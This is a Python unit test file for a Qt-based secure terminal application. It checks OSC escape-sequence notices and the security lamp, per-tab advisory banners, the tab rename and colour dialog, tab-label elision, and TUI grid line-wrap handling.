#!/usr/bin/python3 -Bsu

## Copyright (C) 2026 - 2026 ENCRYPTED SUPPORT LLC <adrelanos@whonix.org>
## See the file COPYING for copying conditions.

## AI-Assisted

"""Offscreen widget tests, half 2: window/settings/launch/IPC, security, TUI grid.

Half of the offscreen widget/window tests; the shared harness (helpers, imports,
APP, pass/fail counters, fmt_of_char, glyph_pt) lives in test_widget_common. Run as
its own process; the coverage gate runs the two halves concurrently and unions it.
"""

from test_widget_common import *   # noqa: F401,F403  (shared harness)

# Every top-level import half 1 makes; half 2 needs its own copy (all stateless).
from PyQt6.QtWidgets import QPlainTextEdit as _QPTE
import json
import re
from pathlib import Path
from PyQt6.QtGui import QWheelEvent
from PyQt6.QtCore import QPoint as _QP, QEvent
from PyQt6.QtWidgets import QPushButton as _QPushButton
from PyQt6.QtCore import QPoint as _QPoint
from PyQt6.QtGui import QMouseEvent, QTextCursor
from PyQt6.QtCore import QPointF
import time as _time
from secure_terminal import sanitize as _S
from secure_terminal.terminal import BOX as _BX, _GridRow as _GR
from PyQt6.QtWidgets import QLabel
from PyQt6.QtGui import QGuiApplication
from PyQt6.QtCore import QPoint
from secure_terminal.terminal import _argv_for_command as _argv
import time as _t5
from PyQt6.QtGui import QClipboard, QHelpEvent
from typing import cast

# --- window: rename, colour, settings round-trip ------------------------------
from secure_terminal.main import (                   # noqa: E402
    MainWindow, _is_font_noise, _read_version, APP_VERSION, MODE_NEUTRAL,
    _TabEditDialog, SecureTabBar,
)
from secure_terminal import settings                 # noqa: E402

def _clipboard():
    return cast(QClipboard, QGuiApplication.clipboard())     # None only without an application


# version: baked from debian/changelog at build, read at runtime, fail open
eq(_read_version(['/no/such/version']), 'unknown', 'missing version file -> unknown')
_vfd, _vf = tempfile.mkstemp(prefix='st-version-')
os.close(_vfd)
with open(_vf, 'w', encoding='utf-8') as _vh:
    _vh.write('1.2.3-4\n')
eq(_read_version([_vf]), '1.2.3-4', 'version file is read and stripped')
os.remove(_vf)
ok(isinstance(APP_VERSION, str) and APP_VERSION, 'APP_VERSION is a non-empty string')

# font-shaping warning filter: the qt.text.font.db flood is dropped, real
# messages pass through
ok(_is_font_noise('qt.text.font.db', 'OpenType support missing for "X", script 9'),
   'font-db warning is noise')
ok(_is_font_noise('', 'OpenType support missing for "Y"'), 'OpenType line is noise')
ok(not _is_font_noise('default', 'some real warning'), 'real message is not noise')
# #11: only the OpenType-missing message is noise -- a DIFFERENT qt.text.font.db warning
# (e.g. a font substitution that may reintroduce a confusable) must still reach stderr.
# The pre-fix `category == 'qt.text.font.db' or ...` swallowed the whole category.
ok(not _is_font_noise('qt.text.font.db', 'Populating font family aliases took 50 ms'),
   'a non-OpenType qt.text.font.db warning is NOT suppressed (only the flood message is)')

win = MainWindow()
win.new_tab()
# an advisory from a terminal surfaces as the window's dismissible banner, OUTSIDE
# any terminal document (never injected, so it cannot be copied as program output).
from PyQt6.QtWidgets import QPushButton as _QPushButton     # noqa: E402
# isHidden(), not isVisible(): the top-level window is never show()n here, so
# isVisible() is False for any child; isHidden() reflects the widget's own flag.
ok(win._banner.isHidden(), 'the advisory banner starts hidden')
win.current().advise_signal.emit('switch to TUI mode to view this program')
ok(not win._banner.isHidden() and 'TUI' in win._banner_label.text(),
   'a terminal advisory shows the window banner (not injected into the terminal)')
ok('switch to TUI' not in win.current().toPlainText(),
   'the advisory text is not injected into the terminal document')
win._banner.findChild(_QPushButton).click()                # the close (X) button
ok(win._banner.isHidden(), 'the banner X button dismisses it')
# an advisory belongs to the tab that raised it, not the whole window: it shows
# only while that tab is current, never over an unrelated tab (codex P2 fix).
ok(win.tabs.count() >= 2, 'two tabs available for the per-tab banner check')
_tabA = win.tabs.widget(0)
_tabB = win.tabs.widget(1)
win.tabs.setCurrentWidget(_tabA)
_tabA.advise_signal.emit('tab A: switch to TUI mode')
ok(not win._banner.isHidden() and 'tab A' in win._banner_label.text(),
   'the advisory shows while its own tab (A) is current')
win.tabs.setCurrentWidget(_tabB)
ok(win._banner.isHidden(), 'the advisory does not hang over a different tab (B)')
win.tabs.setCurrentWidget(_tabA)
ok(not win._banner.isHidden() and 'tab A' in win._banner_label.text(),
   'switching back to tab A shows its own advisory again')
win._dismiss_advisory()
ok(win._banner.isHidden(), 'dismiss clears the current tab advisory')
# OSC-use notice: a program using an OSC escape (stripped in CLI mode) raises the
# banner at most once per TYPE per tab; the type is named.
ok(win._osc_notice, 'the OSC-use notice is on by default')
_octab = win.current()
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab}
_octab.osc_used.emit('osc_clipboard', 52)
_octxt = win._banner_label.text().lower()
ok(not win._banner.isHidden() and 'clipboard' in _octxt
   and 'osc 52' in _octxt and 'write' in _octxt,
   'an OSC escape raises the notice banner, naming the code (OSC 52) and what it does (write)')
win._dismiss_advisory()
_octab.osc_used.emit('osc_clipboard', 52)   # the SAME type again does not re-show
ok(win._banner.isHidden(), 'the OSC notice fires only once per type per tab')
_octab.osc_used.emit('osc_hyperlink', 8)   # a DIFFERENT type does show
_ochtxt = win._banner_label.text().lower()
ok(not win._banner.isHidden() and 'hyperlink' in _ochtxt and 'osc 8' in _ochtxt,
   'a different OSC type raises its own notice, named by code (OSC 8)')
win._dismiss_advisory()
# An UNREGISTERED OSC code is named by its number, not the generic 'an escape'. Fed
# end-to-end (feed_output drives the real read -> _notice_osc classifies ESC]1337 to
# osc_other AND threads the numeric code 1337 through osc_used to the notice), proving the
# code survives classification, not just a hand-emitted signal.
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab}
feed_output(_octab, b'\x1b]1337;foo\x07')     # iTerm2 OSC 1337: no registry entry -> osc_other
_oc1337 = win._banner_label.text().lower()
ok(not win._banner.isHidden() and 'osc 1337' in _oc1337 and 'file transfer' in _oc1337,
   'an unregistered OSC (1337) is named AND described (iTerm2 file transfer) end-to-end')
win._dismiss_advisory()
# ... but an over-cap OSC whose code is unknowable (-1) keeps the generic fallback.
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab}
_octab.osc_used.emit('osc_other', -1)
ok(not win._banner.isHidden() and 'an escape' in win._banner_label.text().lower(),
   'an over-cap OSC with an unknowable code (-1) falls back to "an escape"')
win._dismiss_advisory()
# OSC 1 (icon name) is classified as osc_title (window / tab title), which is muted by
# DEFAULT (OSC_NOTICE_DEFAULT_OFF) -- so a program, or a shell prompt at each new tab,
# using it raises NO banner. Regression: OSC 1 previously fell into the ungated osc_other
# bucket and fired the notice on every new tab.
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab}
feed_output(_octab, b'\x1b]1;icon\x07')          # OSC 1: icon name -> osc_title, muted by default
ok(win._banner.isHidden(),
   'OSC 1 (icon name) is osc_title, muted by default -- no banner on a new tab')
win._dismiss_advisory()
# Per-code descriptions: an UNREGISTERED code (OSC 3, no feature entry -> osc_other) is still
# named AND described; the multi-code colour feature is broken out per code (not lumped as
# 'palette / colours'); OSC 52's read and write senses read distinctly.
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab}
feed_output(_octab, b'\x1b]3;prop\x07')          # OSC 3 (X11 property): unregistered -> osc_other
_oc3 = win._banner_label.text().lower()
ok(not win._banner.isHidden() and 'osc 3' in _oc3 and 'x11 window property' in _oc3,
   'an unregistered OSC (3) is named AND described (set an X11 window property), not a bare number')
win._dismiss_advisory()
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab}
_oc_had_colors_mute = 'osc_colors' in win._osc_notice_off
win._osc_notice_off.discard('osc_colors')        # unmute directly (colour notices are muted by
                                                 # default; bypass the admin-lock gate on the setter)
_octab.osc_used.emit('osc_colors', 11)
_oc11 = win._banner_label.text().lower()
ok(not win._banner.isHidden() and 'osc 11' in _oc11 and 'background colour' in _oc11,
   'OSC 11 is broken out per code (set the default background colour), not lumped as palette/colours')
win._dismiss_advisory()
if _oc_had_colors_mute:
    win._osc_notice_off.add('osc_colors')        # restore the default mute
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab}
_octab.osc_used.emit('osc_clipboard_read', 52)   # same code 52, READ sense
_ocr = win._banner_label.text().lower()
ok(not win._banner.isHidden() and 'osc 52' in _ocr and 'read' in _ocr,
   'OSC 52 read sense reads distinctly from write (read the system clipboard)')
win._dismiss_advisory()
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab}
_octab.osc_used.emit('osc_other', 5)             # OSC 5: no entry in the description table
_oc5 = win._banner_label.text().lower()
ok(not win._banner.isHidden() and 'osc 5' in _oc5 and 'osc 5:' not in _oc5,
   'an OSC code with no accurate description is named by bare number (OSC 5), never guessed')
win._dismiss_advisory()
# disabled globally: a fresh tab's OSC shows nothing; re-enabling re-arms it.
win.new_tab()
_octab2 = win.current()
# F1: the MainWindow set_osc / set_osc_notice / set_osc_notice_type /
# set_tui_autobox_notice handlers were deleted (those settings moved into the Global
# settings dialog). These helpers reproduce their effect on the underlying state so the
# OSC-notice / security-lamp / auto-Box display tests below still exercise the real paths.
def _set_osc_notice(_v):
    win._osc_notice = _v
    win.act_osc_notice.setChecked(_v)
    if not _v:
        win._clear_advisories('osc')
    win._persist()


def _set_osc_notice_type(_k, _notify):
    if _notify:
        win._osc_notice_off.discard(_k)
    else:
        win._osc_notice_off.add(_k)
        win._clear_advisories('osc')
    win._persist()


def _arm_osc(_k, _v):
    win.current().apply_osc(_k, _v)
    win._osc_defaults[_k] = _v
    if _k in win._osc_actions:
        win._osc_actions[_k].setChecked(_v)
    win._default_allow_title = (win._osc_defaults.get('osc_title')
                                or win._osc_defaults.get('osc_notify'))
    if _v:
        win._clear_advisories('osc')
    win._update_security_indicator()
    win._persist()


def _set_freeze_notice(_v):
    ## The "Notify on freeze" setting (config key tui_autobox_notice kept): controls the
    ## passive FROZEN banner raised when an expanding mode auto-freezes a TUI tab.
    win._tui_autobox_notice = _v
    win.act_tui_autobox_notice.setChecked(_v)
    if not _v:
        win._clear_advisories('frozen')
    win._persist()


_set_osc_notice(False)
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab2}
_octab2.osc_used.emit('osc_clipboard', 52)
ok(win._banner.isHidden(), 'the OSC notice is suppressed when notices are all off')
ok((_octab2, 'osc_clipboard') not in win._osc_notified,
   'a suppressed notice does not consume the per-type state')
_set_osc_notice(True)
_octab2.osc_used.emit('osc_clipboard', 52)
ok(not win._banner.isHidden(), 're-enabling the toggle re-arms the OSC notice')
win._dismiss_advisory()
# per-TYPE mute: muting clipboard notices silences that type but not others.
_set_osc_notice_type('osc_clipboard', False)
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab2}
_octab2.osc_used.emit('osc_clipboard', 52)
ok(win._banner.isHidden(), 'a per-type muted OSC notice does not show')
_octab2.osc_used.emit('osc_hyperlink', 8)     # NOT muted by default (unlike title/palette)
ok(not win._banner.isHidden(), 'a non-muted OSC type still notifies')
_set_osc_notice_type('osc_clipboard', True)
win._dismiss_advisory()
# turning notices OFF while showing dismisses the banner immediately.
_octab2.osc_used.emit('osc_cwd', 7)
_set_osc_notice(False)
ok(win._banner.isHidden(), 'switching OSC notices off dismisses a showing banner')
_set_osc_notice(True)
# enabling "allow title / notifications" clears a stale OSC notice.
_set_osc_notice_type('osc_title', True)   # muted by default -> un-mute so it shows
win._osc_notified = {p for p in win._osc_notified if p[0] is not _octab2}
_octab2.osc_used.emit('osc_title', 0)
ok(not win._banner.isHidden(), 'an OSC notice is showing again')
win.set_allow_title(True)
ok(win._banner.isHidden(), 'enabling program title/notifications clears the OSC notice')
win.set_allow_title(False)
win._dismiss_advisory()
# granular OSC controls: a per-feature menu toggle for every OSC feature, applied
# to the tab, persisted, and reflected by the OSC security lamp (green/yellow/red).
ok(set(win._osc_actions) == {f[0] for f in _S.OSC_FEATURES},
   'every OSC feature has its own menu toggle')
ok(win._osc_level()[0] == '#1f8a54', 'the OSC lamp is green when all features are off')
# OSC side-effects are honored ONLY in TUI mode, so enabling a feature in the default
# CLI mode ARMS it (menu checked, applied to the tab) but the lamp stays GREEN -- there
# is no live risk to signal. It reports the 'OSC idle' state.
_arm_osc('osc_hyperlink', True)                    # medium risk, inert in CLI
ok(win._osc_level()[0] == '#1f8a54' and win._osc_level()[1] == 'OSC idle'
   and win.current().osc_enabled('osc_hyperlink')
   and win._osc_actions['osc_hyperlink'].isChecked(),
   'enabling an OSC feature in CLI mode arms it (menu checked, applied) but the lamp stays green (idle)')
_arm_osc('osc_clipboard', True)                    # high risk, still inert in CLI
ok(win._osc_level()[0] == '#1f8a54',
   'even a high-risk OSC feature keeps the lamp green in CLI mode (not honored until TUI)')
if tui_available():
    # In TUI mode the enabled features are LIVE, so the lamp reflects the real risk.
    # set_tui is refused while a program runs, which includes a shell that is still
    # starting under load. set_osc applies asynchronously, so settle the lamp with wait_for.
    ok(wait_for(lambda: not win.current().has_foreground_program()),
       'the shell is at its prompt before the switch to TUI mode')
    win.set_tui(True)
    ok(wait_for(lambda: win._osc_level()[0] == '#e5484d'),
       'in TUI mode the enabled high-risk feature turns the lamp red')
    _arm_osc('osc_clipboard', False)
    ok(wait_for(lambda: win._osc_level()[0] == '#e5a50a'),
       'in TUI mode a remaining medium OSC feature dims the lamp to yellow, applies to the tab')
    win.set_tui(False)
    ok(wait_for(lambda: win._osc_level()[0] == '#1f8a54'),
       'back in CLI mode the lamp returns to green though osc_hyperlink is still armed')
_arm_osc('osc_hyperlink', False)
_arm_osc('osc_clipboard', False)
ok(wait_for(lambda: win._osc_level()[0] == '#1f8a54'),
   'the lamp is green when the features are disabled')
# and the terminal actually EMITS osc_used (once) when a PROGRAM sends OSC to its
# stdout in line mode, and never shows the OSC text in the document. Drive it from
# a program (not typed input, which the tty would echo back in caret form).
_oscsh = os.path.join(tempfile.mkdtemp(prefix='st-osc-'), 'osc.sh')
with open(_oscsh, 'w') as _f:
    _f.write('#!/bin/sh\n'
             'printf "\\033]2;secret-title\\007visible\\n"\n'
             'printf "\\033]0;another\\007more\\n"\n'
             'sleep 2\n')
oscterm = SecureTerminal(command=['/bin/sh', _oscsh])
_oscfired = []
oscterm.osc_used.connect(lambda key: _oscfired.append(key))
oscterm.resize(400, 200)
oscterm.show()
pump(300)
ok(len(_oscfired) >= 1, 'the terminal emits osc_used for OSC output in CLI mode')
_osctext = oscterm.toPlainText()
ok('secret-title' not in _osctext and 'another' not in _osctext,
   'the OSC title text is never shown in the document')
ok('visible' in _osctext, 'the program output around the OSC still shows')
# TUI-symmetry (dev417): a REFUSED OSC is flagged in TUI exactly as in CLI -- the fixed
# grid can neither rename the window nor read the clipboard, so with the title feature at
# its default (disabled) the advisory fires. An ENABLED type is honored, not refused, so
# it does NOT flag (that half is covered in test_widget's _osc_notice_tui).
if tui_available():
    _tuiosc = SecureTerminal(command=['/bin/sh', _oscsh], tui=True)
    _tuifired = []
    _tuiosc.osc_used.connect(lambda key: _tuifired.append(key))
    _tuiosc.resize(400, 200)
    _tuiosc.show()
    pump(300)
    ok('osc_title' in _tuifired,
       'TUI mode flags a REFUSED OSC, symmetric with CLI (dev417)')
# turning on TUI mode auto-dismisses a "use TUI mode" (tui-kind) advisory, but NOT
# an unrelated OSC notice on the same tab (codex P2: only TUI hints are stale).
# Box mode so entering TUI raises no FROZEN notice of its own (Box renders live) --
# this asserts the tui-hint/OSC-notice handling in isolation.
_tuitab = win.current()
win.set_mode('box')
win._on_advise(_tuitab, 'This program wants a full-screen interface. Turn on TUI.')
ok(not win._banner.isHidden(), 'the full-screen advisory is showing before the switch')
win.set_tui(True)
ok(win._banner.isHidden(), 'switching to TUI auto-dismisses the "use TUI mode" banner')
win.set_tui(False)
win._on_advise(_tuitab, 'An application used an OSC escape ...', 'osc')
ok(not win._banner.isHidden(), 'an OSC notice is showing')
win.set_tui(True)
ok(not win._banner.isHidden(), 'enabling TUI does NOT dismiss the OSC notice')
win.set_tui(False)
win._dismiss_advisory()
from PyQt6.QtWidgets import QDialog as _QDlg                  # noqa: E402
# rename now goes through the combined _TabEditDialog; patch its exec() to set a name and
# accept (no real modal), like the old QInputDialog.getText patch did.
_ted_oexec = _TabEditDialog.exec
try:
    def _ted_accept_build(self):
        self._name.setText('build')
        return _QDlg.DialogCode.Accepted
    _TabEditDialog.exec = _ted_accept_build
    win.rename_tab(0)
    eq(win.tabs.tabText(0), 'build', 'tab rename')
finally:
    _TabEditDialog.exec = _ted_oexec
win.set_tab_color(0, QColor('#d83933'))
# the tab colour is now the left accent bar painted by SecureTabBar (the old number
# swatch icon is gone); the accent is pushed to the bar's per-tab model.
eq(win.tabs.tabBar().tab_lines(0)['accent'], '#d83933', 'tab colour -> bar accent')
_term0 = win.tabs.widget(0)
ok(win._tab_colors.get(_term0) == '#d83933', 'tab colour stored')
win.set_tab_color(0, None)
# clearing the colour clears the accent; the tab NUMBER stays (painted unconditionally),
# and _tab_colors is the state that answers whether a colour is set.
ok(win.tabs.tabBar().tab_lines(0)['accent'] is None, 'cleared colour -> no accent')
ok(win._tab_colors.get(_term0) is None, 'tab colour cleared')
# COR-6: the Custom... colour picker returns an INVALID QColor on Cancel, which
# set_tab_color folds into its Clear path -- so passing it straight through erased the
# tab's colour on Cancel. _pick_custom_tab_color guards on isValid(): Cancel is a no-op.
from PyQt6.QtWidgets import QColorDialog as _QCD              # noqa: E402
ok(hasattr(win, '_pick_custom_tab_color'),
   'COR-6: a guarded custom-colour picker (isValid) exists')
if hasattr(win, '_pick_custom_tab_color'):
    win.set_tab_color(0, QColor('#d83933'))
    _o_getcolor = _QCD.getColor
    try:
        setattr(_QCD, 'getColor', staticmethod(lambda *a, **k: QColor()))            # invalid = Cancel
        win._pick_custom_tab_color(0)
        ok(win._tab_colors.get(_term0) == '#d83933',
           'COR-6: Custom... Cancel (invalid QColor) leaves the tab colour unchanged')
        setattr(_QCD, 'getColor', staticmethod(lambda *a, **k: QColor('#1f8a54')))   # a real pick
        win._pick_custom_tab_color(0)
        ok(win._tab_colors.get(_term0) == '#1f8a54',
           'COR-6: Custom... with a valid pick applies the colour')
    finally:
        setattr(_QCD, 'getColor', _o_getcolor)
        win.set_tab_color(0, None)

# _TabEditDialog: the combined rename + tab-colour dialog reached by double-click / context
# 'Rename...'. Drive every method + button directly (no real modal) so the 100% gate covers it.
_ted = _TabEditDialog(win, 'name', '#3b82f6', win._TAB_COLOR_PRESETS)   # seeded WITH a colour
eq(_ted.tab_name(), 'name', '_TabEditDialog seeds the name field')
ok(_ted.tab_colour() is not None and _ted.tab_colour().name() == '#3b82f6',
   '_TabEditDialog seeds the current colour')
_ted_btns = {b.text(): b for b in _ted.findChildren(_QPushButton)}
_ted_btns['Green'].click()                                  # preset button -> _set(QColor)
ok(_ted.tab_colour().name() == '#1f8a54', '_TabEditDialog preset sets the pending colour')
_ted_btns['No colour'].click()                              # clear -> _set(None)
ok(_ted.tab_colour() is None, '_TabEditDialog "No colour" clears the selection')
_ted._set(QColor())                                         # invalid folds to None
ok(_ted.tab_colour() is None, '_TabEditDialog _set folds an invalid colour to None')
_o_gc2 = _QCD.getColor
try:
    setattr(_QCD, 'getColor', staticmethod(lambda *a, **k: QColor('#e5a50a')))    # a real pick
    _ted_btns['Custom...'].click()
    ok(_ted.tab_colour().name() == '#e5a50a', '_TabEditDialog Custom... applies a valid pick')
    setattr(_QCD, 'getColor', staticmethod(lambda *a, **k: QColor()))             # Cancel = invalid
    _ted_btns['Custom...'].click()
    ok(_ted.tab_colour().name() == '#e5a50a', '_TabEditDialog Custom... Cancel is a no-op')
finally:
    setattr(_QCD, 'getColor', _o_gc2)
_ted.deleteLater()
_ted2 = _TabEditDialog(win, '', None, win._TAB_COLOR_PRESETS)          # seeded WITHOUT a colour
ok(_ted2.tab_colour() is None, '_TabEditDialog with no current colour starts cleared')
_ted2.deleteLater()

# rename_tab applies BOTH name and colour on accept, and changes nothing on cancel.
_ted_oexec2 = _TabEditDialog.exec
try:
    def _ted_accept_red(self):
        self._set(QColor('#d83933'))
        self._name.setText('reddish')
        return _QDlg.DialogCode.Accepted
    _TabEditDialog.exec = _ted_accept_red
    win.rename_tab(0)
    eq(win.tabs.tabText(0), 'reddish', 'rename_tab applies the dialog name')
    ok(win._tab_colors.get(win.tabs.widget(0)) == '#d83933',
       'rename_tab applies the dialog colour (incl. via the combined dialog)')
    _TabEditDialog.exec = lambda self: _QDlg.DialogCode.Rejected
    win.rename_tab(0)
    eq(win.tabs.tabText(0), 'reddish', 'rename_tab Cancel leaves the tab unchanged')
    # finding 9: accepting UNCHANGED (e.g. to set only a colour) must NOT freeze the prefilled
    # cwd default into a user title -- the tab keeps tracking the directory.
    _fn_term = win.tabs.widget(0)
    win._user_titles.pop(_fn_term, None)                 # no user title -> label tracks cwd
    _TabEditDialog.exec = lambda self: (self._set(QColor('#3b82f6')),
                                        _QDlg.DialogCode.Accepted)[1]
    win.rename_tab(0)                                     # accept unchanged name, new colour only
    ok(_fn_term not in win._user_titles,
       'finding9: accepting Edit Tab unchanged does not store the cwd default as a user title')
    ok(win._tab_colors.get(_fn_term) == '#3b82f6',
       'finding9: the colour still applies when only the colour was chosen')
finally:
    _TabEditDialog.exec = _ted_oexec2
win.set_tab_color(0, None)

# finding 1: the Edit Tab dialog must apply the configured menu (UI) scale like every other
# dialog -- rename_tab calls _select_labels(dlg, self._ui_scale) before exec(), so its chrome
# enlarges when the menu size is raised. Record the dialog font at exec time (after rename_tab
# applied the scale) and compare to an unscaled reference. Canary: drop the _select_labels call
# -> the exec-time size equals the base and this fails.
_ted_ref = _TabEditDialog(win, 'x', None, win._TAB_COLOR_PRESETS)
_base_pt = _ted_ref.font().pointSizeF()
_ted_ref.deleteLater()
_us_save = win._ui_scale
_seen_pt = []
_ted_oexec3 = _TabEditDialog.exec
try:
    win._ui_scale = 150

    def _exec_record_pt(self):
        _seen_pt.append(self.font().pointSizeF())
        return _QDlg.DialogCode.Rejected

    _TabEditDialog.exec = _exec_record_pt
    win.rename_tab(0)
    ok(_seen_pt and _seen_pt[0] > _base_pt,
       'finding1: the Edit Tab dialog enlarges its font to the menu (UI) scale before exec')
finally:
    _TabEditDialog.exec = _ted_oexec3
    win._ui_scale = _us_save

# tab-title elide floor: a SHORT label is never squeezed below its natural width, so a crowded
# bar can no longer middle-elide it ("dev725" -> "1..25"); a LONG label's floor is capped below
# natural (Qt may shrink it, where _paint_content middle-elides its ends). Test the bar in
# isolation so it does not perturb win's index-based tests.
_mbar = SecureTabBar()
_mbar.addTab('dev725')                                       # short
_mbar.addTab('x' * 40)                                       # long
eq(_mbar.minimumTabSizeHint(0).width(), _mbar.tabSizeHint(0).width(),
   'short tab: min hint == natural (never squeezed, "dev725" always shows in full)')
ok(_mbar.minimumTabSizeHint(1).width() < _mbar.tabSizeHint(1).width(),
   'long tab: min hint capped below natural (elides past the cap, keeps trailing digits)')
# The floor is a CONSTANT "number + _MIN_LABEL_CHARS + chrome", so a longer label does NOT
# shrink it further (the bug: measuring excess in DemiBold against a regular-font hint made
# the floor DECREASE with length, re-squeezing long names below readability).
_mbar.setTabText(1, 'm' * 40)
_min40 = _mbar.minimumTabSizeHint(1).width()
_mbar.setTabText(1, 'm' * 80)
_min80 = _mbar.minimumTabSizeHint(1).width()
# The floor is constant to within sub-pixel FONT ROUNDING (tabSizeHint's internal label measure
# and horizontalAdvance round independently, so 40 vs 80 chars can differ by ~1px across fonts);
# the point is it does NOT drift with length. The bug drifted 33px (160 -> 127); allow <=2px.
ok(abs(_min40 - _min80) <= 2,
   'long-label min hint is a CONSTANT floor (%d vs %d) -- does not shrink with name length'
   % (_min40, _min80))
_mbar.deleteLater()

# A SHORT label must stay FULL when its tab shows the RESERVED marker slot (a busy session tab's
# activity glyph, or a bell): _paint_content draws a marker left of the close button, shrinking the
# label's draw area, so without reserving it a short name middle-elides ('dev778' -> 'dev...').
# _RESERVED_MARKERS slots are reserved (ONE -- the common single-marker case; the rare bell+activity
# at once briefly elides, width prioritised, see SecureTabBar._RESERVED_MARKERS). Assert the
# reservation behaviourally on a bare bar (no close button -- super()'s close-button reservation and
# _paint_content's close-button subtraction cancel, so this is representative of the closable tab
# too): the label area left after the left chrome + pad + the reserved marker(s) still fits the full
# DemiBold "N  label". Mirrors _paint_content's avail math. Canary: drop markers_w from tabSizeHint
# and avail no longer fits the label.
from PyQt6.QtGui import QFont as _QFb, QFontMetrics as _QFMb   # noqa: E402
_eb = SecureTabBar()
_eb.addTab('dev778')
_ef = _QFb(_eb.font()); _ef.setWeight(_QFb.Weight.DemiBold)
_efm = _QFMb(_ef)
_etext = '%d  %s' % (1, 'dev778')
_eleft = 2 + _eb._ACCENT_W + _eb._PAD + _eb._GLYPH + 5          # _paint_content left chrome (x)
_eright = _eb._PAD + _eb._RESERVED_MARKERS * (_eb._GLYPH + 4)   # pad + reserved marker slot(s)
_eavail = _eb.tabSizeHint(0).width() - _eleft - _eright
ok(_eavail >= _efm.horizontalAdvance(_etext),
   'short tab reserves room for the DemiBold label even with the reserved marker slot '
   '(avail %d >= label %d), so "dev778" never elides' % (_eavail, _efm.horizontalAdvance(_etext)))
_eb.deleteLater()

# GRID mode is NOT reflowed on resize (SETTLED): rebuilding a grid tab under a LIVE foreground
# program (claude/tmux -- a full-canvas TUI that repaints on SIGWINCH) would interleave the
# rebuilt frame with the program's ongoing cursor-addressed output and CORRUPT the buffer. A
# grid resize must only re-sync the winsize -- it must NOT arm the debounced reflow.
_re = SecureTerminal(command='/bin/cat', tui=True)
_re.show(); _re.resize(600, 400)
# The wayland resize-configure applies ASYNCHRONOUSLY: a bare processEvents races it and, under
# CI's loaded parallel coverage run, reads the grid BEFORE the new width lands -> an intermittent
# false fail on the "columns changed" precondition. wait_for pumps until the size actually takes
# effect (exactly the queued-apply race wait_for's docstring describes).
wait_for(lambda: _re.width() >= 560)                # the 600px window resize has landed
feed_output(_re, ('C' * 200 + '\r\n').encode())     # retained grid output
_re._reflow_timer.stop()
_re_cols0 = _re._screen.columns
# count grid REBUILDS: a re-seed would call _make_screen, clobbering a live program's canvas
_re_rebuilds = []
_re_oms = _re._make_screen


def _re_counting_make_screen():
    _re_rebuilds.append(1)
    return _re_oms()


_re._make_screen = _re_counting_make_screen
_re.resize(300, 400)                                # narrower -> grid width changes
wait_for(lambda: _re._screen.columns != _re_cols0)  # wait out the async configure, not one pump
_re._make_screen = _re_oms
ok(_re._screen.columns != _re_cols0 and not _re._reflow_timer.isActive() and not _re_rebuilds,
   'a GRID resize re-syncs winsize but does NOT arm a reflow or rebuild the grid (no corruption)')
_re.shutdown()

# finding 1: a long line drawn at the BOTTOM row SCROLLS mid-draw; its wrap-continuation rows
# must still be flagged (marked by linefeed BEFORE the scroll, by row object, not a post-draw
# index range that misses rows scrolled into history.top), so _grid_text -- used by the
# keep-screen exit bake -- rejoins the logical line instead of splitting it permanently.
_sc = SecureTerminal(command='/bin/cat', tui=True)
_sc.resize(400, 300); _sc.show(); APP.processEvents()
_sc._tui_grid_size = lambda: (10, 4)           # tiny grid so a long line scrolls while drawn
_sc._make_screen()
feed_output(_sc, ('Z' * 60).encode())          # 60 chars at 10x4 wraps AND scrolls off the top
ok(any(l.count('Z') >= 40 for l in _sc._grid_text().split('\r\n')),
   'finding1: a bottom-row line that scrolled while drawn is rejoined by _grid_text (>=40 on one line)')
_sc.shutdown()

# codex7/grok2: a cursor-addressed overwrite of a row that is STILL a wrap continuation must
# keep it joined -- the over-eager resting-row clear (removed) wrongly split it. abcdefghij at
# 5 cols wraps to abcde/fghij; ESC[1;1H X -> Xbcde, still ONE logical line.
_ov = SecureTerminal(command='/bin/cat', tui=True)
_ov.resize(400, 300); _ov.show(); APP.processEvents()
_ov._tui_grid_size = lambda: (5, 6)
_ov._make_screen()
feed_output(_ov, b'abcdefghij\x1b[1;1HX')
_ov._render_tui(); APP.processEvents()
ok('Xbcdefghij' in _ov._grid_text(),
   'codex7: a cursor-overwrite of a still-wrapped row keeps the logical line joined')
_ov.shutdown()

# grok3: erasing a wrapped row (to end / whole line) drops its continuation flag, so _grid_text
# does not glue the blanked row onto the next logical line.
_er = SecureTerminal(command='/bin/cat', tui=True)
_er.resize(400, 300); _er.show(); APP.processEvents()
_er._tui_grid_size = lambda: (5, 6)
_er._make_screen()
feed_output(_er, b'abcdefghij')                 # row0 abcde (wrapped), row1 fghij
feed_output(_er, b'\x1b[1;1H\x1b[2K')           # cursor to row0, erase the whole line
_er._render_tui(); APP.processEvents()
ok(any(l == 'fghij' for l in _er._grid_text().split('\r\n')),
   'grok3: an erased wrapped row is not glued onto the next logical line')
_er.shutdown()

# grok4: after a WIDEN, a wrapped row still holds only its old-width cells (pyte does not
# backfill); _grid_text reads to the WRITTEN extent, not scr.columns, so no trailing spaces
# are injected into the MIDDLE of the joined logical line.
_g4 = SecureTerminal(command='/bin/cat', tui=True)
_g4.resize(400, 300); _g4.show(); APP.processEvents()
_g4._tui_grid_size = lambda: (5, 6)
_g4._make_screen()
feed_output(_g4, b'abcdefghij')                 # abcde (wrapped) / fghij at width 5
_g4._screen.resize(6, 20)                        # WIDEN the pyte screen; rows keep 5-col content
ok('abcdefghij' in _g4._grid_text(),
   'grok4: a widened wrapped row is read to its extent (no spaces injected mid-logical-line)')
_g4.shutdown()

# slow-path (non-ASCII) autowrap is flagged too, so _grid_text joins a wrapped FOREIGN line.
_sw = SecureTerminal(command='/bin/cat', tui=True)
_sw.resize(400, 300); _sw.show(); APP.processEvents()
_sw._tui_grid_size = lambda: (10, 8)
_sw._make_screen()
_eacute = chr(0x00e9)                                # e-acute; chr() keeps this file ASCII-only
feed_output(_sw, (_eacute * 30).encode('utf-8'))    # 30 e-acute wrap at 10 cols (slow path)
_sw._render_tui(); APP.processEvents()
ok(_eacute * 30 in _sw._grid_text(),
   'slow-path (non-ASCII) autowrap rows join into one logical line in _grid_text')
_sw.shutdown()

